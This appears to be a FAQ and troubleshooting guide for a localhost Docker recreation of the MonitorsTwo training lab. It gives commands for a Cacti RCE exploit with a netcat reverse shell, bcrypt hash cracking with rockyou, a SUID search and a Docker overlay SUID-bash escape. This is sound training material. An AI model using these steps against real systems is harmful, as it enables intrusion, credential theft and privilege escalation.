# MonitorsTwo Lab - FAQ & Troubleshooting

## ❓ Frequently Asked Questions

### Q1: Why can't I use a VM for this lab?

**A**: The original setup uses Vagrant + VirtualBox. If you can't use VMs (hardware limitations, nested virtualization disabled, etc.), running the lab directly on your Linux host with Docker is the alternative. The Docker containers provide isolation for the vulnerable services.

---

### Q2: Is it safe to run this on my main machine?

**A**: The lab has safety measures:
- ✅ Binds only to `127.0.0.1` (localhost only)
- ✅ No external network exposure by default
- ⚠️ BUT it contains real vulnerabilities

**Best practices**:
1. Keep it on localhost only (never change to 0.0.0.0)
2. Use a firewall to block external access
3. Shut down when not practicing
4. Ideally use a dedicated/isolated machine
5. Don't run on production systems

---

### Q3: My Docker version is >= 20.10.9. Can I still use the lab?

**A**: Yes! You can complete 90% of the lab (Phases 1-8):
- ✅ Web enumeration
- ✅ RCE exploitation
- ✅ Container privilege escalation
- ✅ Database credential dumping
- ✅ Password cracking
- ✅ SSH access

❌ **Phase 9** (CVE-2021-41091 Docker escape) won't work because the vulnerability is patched.

**Learning value**: You still learn 90% of the techniques. The Docker escape is just one technique among many.

---

### Q4: Should I downgrade Docker to make Phase 9 work?

**A**: **NOT RECOMMENDED** on production or daily-use systems because:
- Security risk (you'd be vulnerable to real attacks)
- May break other Docker containers
- System instability

**Alternatives**:
1. Accept learning Phases 1-8 only
2. Use a separate dedicated machine for the lab
3. Use the original VM method (Vagrant)
4. Read and understand the exploit conceptually

---

### Q5: Do I need rockyou.txt for password cracking?

**A**: Yes, for realistic cracking. Download it:

```bash
# If not in /usr/share/wordlists/
cd ~/Downloads
wget https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt
# Or
sudo apt install wordlists
sudo gunzip /usr/share/wordlists/rockyou.txt.gz
```

---

### Q6: Can I solve this lab multiple times?

**A**: Yes! 

**Quick reset**:
```bash
docker compose restart
```

**Full reset** (clears all data):
```bash
docker compose down -v
./start-lab.sh
```

---

### Q7: What if I can't crack the hash?

**Possible reasons**:
1. **Wrong wordlist**: Ensure you're using `rockyou.txt`
2. **Wrong hash**: Verify you copied the complete hash
3. **Wrong mode**: bcrypt is mode `3200` in hashcat
4. **Hardware**: bcrypt is slow (can take 10-30 minutes)

**Workaround**: If cracking takes too long, you can cheat for learning:
```bash
# In the restored database, marcus password is: funkymonkey
# Skip to Phase 8 directly for learning purposes
```

---

### Q8: The exploit doesn't give me a reverse shell. What's wrong?

**Common issues**:

1. **Listener not running**:
   ```bash
   # Check if netcat is listening
   netstat -tulpn | grep 4444
   ```

2. **Port already in use**:
   ```bash
   # Use a different port
   nc -lvnp 5555
   # Update exploit command with --LPORT=5555
   ```

3. **Firewall blocking**:
   ```bash
   # For localhost, usually not an issue
   # But check: sudo ufw status
   ```

4. **Wrong URL**:
   ```bash
   # Ensure full path: http://127.0.0.1:8080/cacti
   # NOT: http://127.0.0.1:8080
   ```

---

### Q9: I lost my reverse shell. How do I get back in?

```bash
# Method 1: Re-run the exploit
python3 CVE-2022-46169.py -u http://127.0.0.1:8080/cacti --LHOST=127.0.0.1 --LPORT=4444

# Method 2: Docker exec (easier)
docker exec -it $(docker ps -q --filter ancestor=lab-cacti-portable:1.2.22) /bin/bash

# Method 3: Find container name
docker ps
docker exec -it <container_name> /bin/bash
```

---

### Q10: Where do I find the user flag and root flag?

**Important**: This is a **lab recreation**, not the actual HTB box. 

The original box had:
- User flag in `/home/marcus/user.txt`
- Root flag in `/root/root.txt`

**In this lab**:
- No flags are pre-placed (this is a learning environment)
- You can create your own flags for practice:

```bash
# As marcus
echo "USER_FLAG{test_user_flag_here}" > ~/user.txt

# As root (after privilege escalation)
echo "ROOT_FLAG{test_root_flag_here}" > /root/root.txt
```

---

## 🔧 Troubleshooting Guide

### Problem: "Cannot connect to Docker daemon"

**Symptoms**:
```
Cannot connect to the Docker daemon at unix:///var/run/docker.sock
```

**Solutions**:
```bash
# Start Docker service
sudo systemctl start docker
sudo systemctl enable docker

# Add yourself to docker group
sudo usermod -aG docker $USER
# Log out and back in

# Check status
sudo systemctl status docker
```

---

### Problem: "Port 8080 already in use"

**Symptoms**:
```
Error starting userland proxy: listen tcp4 0.0.0.0:8080: bind: address already in use
```

**Solutions**:
```bash
# Find what's using port 8080
sudo lsof -i :8080
sudo netstat -tulpn | grep 8080

# Kill the process
sudo kill -9 <PID>

# Or change the port in docker-compose.yml
# Edit: ports: - "127.0.0.1:9090:80"
```

---

### Problem: "Database connection failed"

**Symptoms**:
```
ERROR: Can't connect to MySQL server on 'db'
```

**Solutions**:
```bash
# Check if DB container is running
docker compose ps

# Check DB logs
docker compose logs db

# Restart DB
docker compose restart db

# Wait longer (DB takes ~30 seconds to initialize)
sleep 30

# If still failing, full restart
docker compose down
docker compose up -d
```

---

### Problem: "Cacti shows blank page"

**Solutions**:
```bash
# Check container logs
docker compose logs cacti

# Check if PHP-FPM is running
docker exec -it $(docker ps -q) ps aux | grep php

# Check nginx config
docker exec -it $(docker ps -q) cat /etc/nginx/sites-available/default

# Full restart
docker compose restart cacti

# Clear browser cache
# Try in incognito/private mode
```

---

### Problem: "Cannot find capsh SUID"

**Solutions**:
```bash
# Full SUID search
find / -perm -4000 2>/dev/null

# Check if libcap2-bin is installed in container
dpkg -L libcap2-bin 2>/dev/null

# Check the Dockerfile built correctly
docker images | grep cacti

# Rebuild if needed
docker compose build --no-cache cacti
```

---

### Problem: "Marcus user doesn't exist in database"

**Symptoms**:
```
select * from user_auth;
# Shows only admin and guest
```

**Solutions**:

**Option A: Restore from backup** (if available):
```bash
docker compose down
docker compose up -d db
sleep 20
docker compose exec -T db sh -c 'exec mariadb -uroot -proot_cacti' < backups/monitorstwo-database.sql
docker compose up -d cacti
```

**Option B: Create manually**:
1. Login to Cacti as admin
2. Go to Console → Configuration → Users
3. Click "Add" (+ icon)
4. Fill in:
   - Username: `marcus`
   - Password: `funkymonkey` (or anything you want)
   - Email: `marcus@monitorstwo.htb`
5. Save

The hash will be automatically created in `user_auth` table.

---

### Problem: "Hashcat not cracking password"

**Symptoms**:
```
Status: Exhausted
# Or very slow progress
```

**Solutions**:

```bash
# 1. Verify hash format
cat hash.txt
# Should start with: $2y$10$

# 2. Verify rockyou.txt exists
ls -lh /usr/share/wordlists/rockyou.txt

# 3. Use correct mode
hashcat -m 3200 hash.txt rockyou.txt

# 4. If GPU issues, force CPU
hashcat -m 3200 --force hash.txt rockyou.txt

# 5. Check if password is in wordlist
grep "funkymonkey" /usr/share/wordlists/rockyou.txt
# Should return: funkymonkey

# 6. Last resort: Try john instead
john --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

---

### Problem: "SSH connection refused to marcus"

**Symptoms**:
```
ssh: connect to host localhost port 22: Connection refused
```

**Solutions**:
```bash
# Check if SSH service is running on HOST
sudo systemctl status ssh

# Start if stopped
sudo systemctl start ssh

# Check if marcus user exists
id marcus

# Create if doesn't exist
sudo useradd -m -s /bin/bash marcus
sudo passwd marcus  # Set: funkymonkey

# Ensure password auth is enabled
sudo grep "PasswordAuthentication" /etc/ssh/sshd_config
# Should be: PasswordAuthentication yes

# Restart SSH
sudo systemctl restart ssh
```

---

### Problem: "CVE-2021-41091 exploit not working"

**Symptoms**:
```
./exp.sh
# Shows: No vulnerable containers found
```

**Solutions**:

```bash
# 1. Check Docker version (must be < 20.10.9)
docker --version

# 2. Ensure SUID bash exists in container
docker exec $(docker ps -q) ls -la /bin/bash
# Should show: -rwsr-xr-x (note the 's')

# 3. If not SUID, set it again
docker exec $(docker ps -q) chmod u+s /bin/bash

# 4. Check container is running
docker ps --filter ancestor=lab-cacti-portable:1.2.22

# 5. Manual exploitation
# Find the overlay directory
sudo find /var/lib/docker/overlay2 -name bash -perm -4000 2>/dev/null
# Execute the found bash
<path-to-bash> -p
```

---

### Problem: "Permission denied accessing Docker commands"

**Symptoms**:
```
Got permission denied while trying to connect to the Docker daemon socket
```

**Solutions**:
```bash
# Add user to docker group
sudo usermod -aG docker $USER

# Apply group changes
newgrp docker

# Or log out and back in

# Verify
groups | grep docker

# If still issues, use sudo
sudo docker compose up -d
```

---

## 🐛 Common Mistakes

### 1. Wrong URL Path
❌ `http://127.0.0.1:8080/`  
✅ `http://127.0.0.1:8080/cacti/`

### 2. Forgetting to Start Listener
```bash
# Always start listener BEFORE running exploit
nc -lvnp 4444
```

### 3. Copying Partial Hash
```bash
# Copy ENTIRE hash including $2y$10$...
# Not just the last part
```

### 4. Running Commands in Wrong Context
- Some commands run on HOST
- Some commands run in CONTAINER
- Read the guide carefully!

### 5. Not Waiting for Services
```bash
# DB and Cacti need time to start
# Wait 30-60 seconds after "docker compose up -d"
```

---

## 📊 Expected vs Actual Results

### After Each Phase

| Phase | Expected Result | How to Verify |
|-------|----------------|---------------|
| 1 - Recon | Port 8080 open, Cacti identified | `nmap 127.0.0.1` |
| 2 - Default Creds | Admin dashboard access | Browser shows "Console" tab |
| 3 - RCE | Shell as www-data | `id` shows uid=33(www-data) |
| 4 - Container Enum | Found .dockerenv, capsh | `ls /.dockerenv` succeeds |
| 5 - Container Root | Root in container | `id` shows uid=0(root) |
| 6 - DB Dump | Marcus hash extracted | Long bcrypt string shown |
| 7 - Hash Crack | Password revealed | hashcat shows "funkymonkey" |
| 8 - SSH | Shell as marcus on host | `hostname` shows host, not container |
| 9 - Docker Escape | Root on host | `id` shows euid=0(root) on host |

---

## 🔍 Verification Commands

After completing each phase, verify your position:

```bash
# Am I in a container or on the host?
ls /.dockerenv  # Exists? Container. Doesn't exist? Host.

# What user am I?
id
whoami

# What system am I on?
hostname
uname -a
ip addr

# Can I access Docker? (only on host)
docker ps

# Where am I in the filesystem?
pwd
ls -la
```

---

## 📞 Still Stuck?

If you're still having issues:

1. **Read error messages carefully** - They often tell you what's wrong
2. **Check Docker logs**: `docker compose logs`
3. **Restart fresh**: `docker compose down -v && ./start-lab.sh`
4. **Review the main guide**: Read `LOCAL-SETUP-GUIDE.md` again
5. **Search the error**: Google/search the exact error message
6. **Document your issue**: Write down exactly what you did and what happened

---

## 🎯 Learning Tips

1. **Don't rush**: Take time to understand each step
2. **Take notes**: Document your process
3. **Experiment**: Try variations of commands
4. **Read man pages**: `man nmap`, `man ssh`, etc.
5. **Google CVEs**: Understand the vulnerabilities deeply
6. **Ask "why?"**: Why does each technique work?
7. **Practice**: Repeat the lab to build muscle memory

---

**Remember**: Making mistakes is part of learning. Every error teaches you something! 🚀
